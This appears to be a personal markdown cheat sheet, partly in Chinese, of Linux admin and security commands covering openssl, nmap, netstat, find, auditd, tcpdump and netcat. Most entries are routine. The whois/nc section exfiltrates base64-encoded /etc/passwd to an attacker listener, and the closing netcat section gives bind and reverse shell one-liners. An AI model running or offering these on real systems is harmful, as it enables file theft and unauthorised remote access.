shell commands
================
### ps
  * see every process running as root (real & effective ID) in user format：
    ```
    ps -U root -u root u
    ```
### openssl
  * 获取服务器端的证书链，末端就是根证书：
    ```
    openssl s_client -connect [ip]:[port] –showcerts
    ```
  * 服务器端验证客户端身份，通过指定客户端证书：
    ```
    openssl s_client -connect [ip]:[port] -cert [serverCA.pem] -state
    ```
  * 查看证书的具体内容：
    ```
    openssl x509 -text -in [server.pem]
    echo | openssl s_client -connect [ip]:[port] 2>/dev/null | openssl x509 -text
    ```

  * 解析配置的ciphers，查看密钥交换算法等信息：
    ```
    openssl ciphers -v -s -tls1_2 'EECDH+ECDSA+AESGCM:!MEDIUM:!LOW:!aNULL:!eNULL:!EXPORT:!3DES:!DES:!MD5:!PSK:!RC4'|grep TLSv1.2
    ```
  * Verifying a Private Key Matches a Certificate
    ```
    (openssl x509 -modulus -noout -in server_cert.crt | openssl md5 ; openssl rsa -modulus -noout -in server_pri.key | openssl md5) | uniq
    ```
  * 查询系统中OpenSSL库版本信息：
    ```
    while IFS= read -r line; do echo $line; strings $line|grep "OpenSSL 1.0"; echo "====="; done < <(find / -name libssl* 2>/dev/null)
    ```
### whois and nc
  * 客户端(被攻击者)：
    ```
    whois -h [server_ip] -p 4444 `cat /etc/passwd | base64`
    ```
  * 服务端(攻击者)：
    ```
	nc -l -p 4444
    ```
### nmap
  * 扫描加速方法：
	```
	[Linux]
    echo '0' > /proc/sys/net/ipv4/icmp_ratemask
	
    [Solaris]
	ndd -set /dev/ip ip_icmp_err_interval 0
	```
  * TCP端口扫描：
    ```
    nmap -sS -sV -v3 -sC -Pn -n -p1-65535 --max-scan-delay 10 --reason -oX scan_tcp_result.xml [ip_addr]
    ```
  * TLS/SSL端口扫描：
    ```
    nmap -sS -v3 --script=ssl* -sV -n -p [port] [ip_addr]
    ```
  * UDP端口扫描：
    ```
    nmap -sU -A -v3 -Pn -n -p1-65535 --max-scan-delay 10 --reason -oX scan_udp_result.xml [ip_addr]
    ```
  * 探测主机存活：  
    - *默认的主机存活发现四种方式：*
        + ICMP echo request
        + TCP SYN to port 443
        + TCP ACK to port 80
        + ICMP timestamp request  
    
    + *仅用ICMP echo发现存活的主机：*
    ```
    nmap -sn -PE -n 192.168.0.0/24
    ```
### netstat
  * 查询tcp协议监听的端口，并显示进程id、进程名及用户属主：
    ```
    netstat -tnple
    ```
  * 查询udp协议监听的端口，并显示进程id、进程名及用户属主：
    ```
    netstat -unple
    ```
  * 监控激活状态的tcp连接：
    ```
    while :; do netstat -natp >> activeNetworkConnections.log; sleep 1; done;
    ```
  * 查询绑定在本地的TCP端口：
    ```
    netstat -tple --numeric-hosts --numeric-ports|grep -e "127.0.0.1:" -e "::1:"
    ```
### find
  * 查找无主文件是否存在
    ```
    find / \( -nouser -o -nogroup \) -print
    ```
  * 查找设置了setuid和setgid位的文件
    ```
    find / -type f \( -perm -4000 -o -perm -2000 \) -print
    ```
  * 查找SQLite数据库文件
    ```
    find / -type f|xargs file|egrep -i "sqlite.*database"
    ```
### python:pyftpdlib
  * 一行python命令开启ftp服务
    ```
    python -m pyftpdlib -p 2121
    ```
### ipcs 检查消息队列、共享内存和信号量的读写修改权限
  * ipcs -m     //IPC共享内存资源
    ```   
    ------ Shared Memory Segments --------
    key        shmid      owner      perms      bytes      nattch     status      
    0x20170108 720897     root       666        4096       2                       
    0x00000000 4784130    root       600        1028       2          dest         
    ```
  * ipcs -q     //IPC消息队列资源
    ```
    ------ Message Queues --------
    key        msqid      owner      perms      used-bytes   messages    
    0x8400152c 98307      root       600        0            0           
    0x00001e61 425992     root       666        0            0           
    ```
  * ipcs -s     //IPC信号量资源
    ```
    ------ Semaphore Arrays --------
    key        semid      owner      perms      nsems     
    0x20161227 65536      root       666        1 
### inotify-tools Linux系统文件监控
  * inotifywait     //收集有关文件访问信息
    ```   
    inotifywait -o /tmp/etc.log -mrq --timefmt '%y/%m/%d/%H:%M' --format '%T %w %f %e' -e create,modify,move,delete /etc
    ```   
  * inotifywatch    //收集被监视的文件系统的统计数据
    ```
    inotifywatch -v -e access -e modify -t 60 -r ~/.beagle
    ```
  * inotifywait --exclude     //排除指定后缀文件  
    不支持两次--exclude，否则后面的规则将覆盖前面的规则
    ```
    排除监控已.tar.gz或.rpm的文件
    inotifywait --exclude '^(.*\.tar\.gz|.*\.rpm)$ /home
    ```
### 一行开启http_server
  * python2
    ```   
    python -m SimpleHTTPServer 8888
    ```   
  * python3
    ```
    python3 -m http.server
    ```
  * php
    ```
    php -S IP:Port -t ~/webserverroot
    ```
### lsof
  * find listening TCP port list by process PID(IPv4 or IPv6)
    ```   
	lsof -i4 -P -n | grep LISTEN | grep "process_id"
	lsof -i6 -P -n | grep LISTEN | grep "process_id"
	lsof -i -P -n | grep LISTEN | grep "process_name"
    ```   
  * find listening UDP port list by process PID(IPV4 or IPv6)
    ```   
    lsof -P -n -i 4UDP
    lsof -P -n -i 6UDP
    ```   
  * find TCP port binding 192.168.0.1
    ```
    lsof -i TCP@192.168.0.1 -P -n | grep LISTEN
    ```
### audit
  * auditctl - a utility to assist controlling the kernel's audit system
    ```   
	auditctl -w /etc/shadow -p wa -k identity
    auditctl -a always,exit -F path=/etc/shadow -F perm=wa
	auditctl -d always,exit -F path=/etc/shadow -F perm=wa -k identity
    ```   
  * ausearch - a tool to query audit daemon logs
    ```   
    ausearch -i -k delete -if /var/log/audit/audit.log.4
    ```   
  * aureport - a tool that produces summary reports of audit daemon logs
    ```
    aureport -x --summary -i
    ```
### tcpdump
  * capture only ssl/tls handshake
    ```   
    tcpdump -ni eth0 -p -s 65535 -c 300 "tcp and host www.baidu.com and port 443" -w tls.cap
    ```   
  * monitor HTTP traffic including request and response headers and message body
    ```   
    tcpdump -i lo -A -s0 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) != 0)'
    ```   
  * capture loopback traffic on port 8989
    ```   
    tcpdump -i lo -nn -s0 -vv port 8989
    ```   
### netcat/nc
  * UDP mode connect
    ```   
    [server]
      netcat -ul -p 8888
    [client]
      netcat -u server_ip_addr 8888
    ```   
  * create a remote shell
    ```   
    [remote server]
      nc -l -p 8088 -e /usr/bin/bash
    [local client]
      nc remote_server_ip 8088
    ```   
  * create a reverse shell
    ```   
    [local server]
      nc -l -p 8088
    [remote client]
      nc -e /bin/bash local_server_ip 8088
    ```   
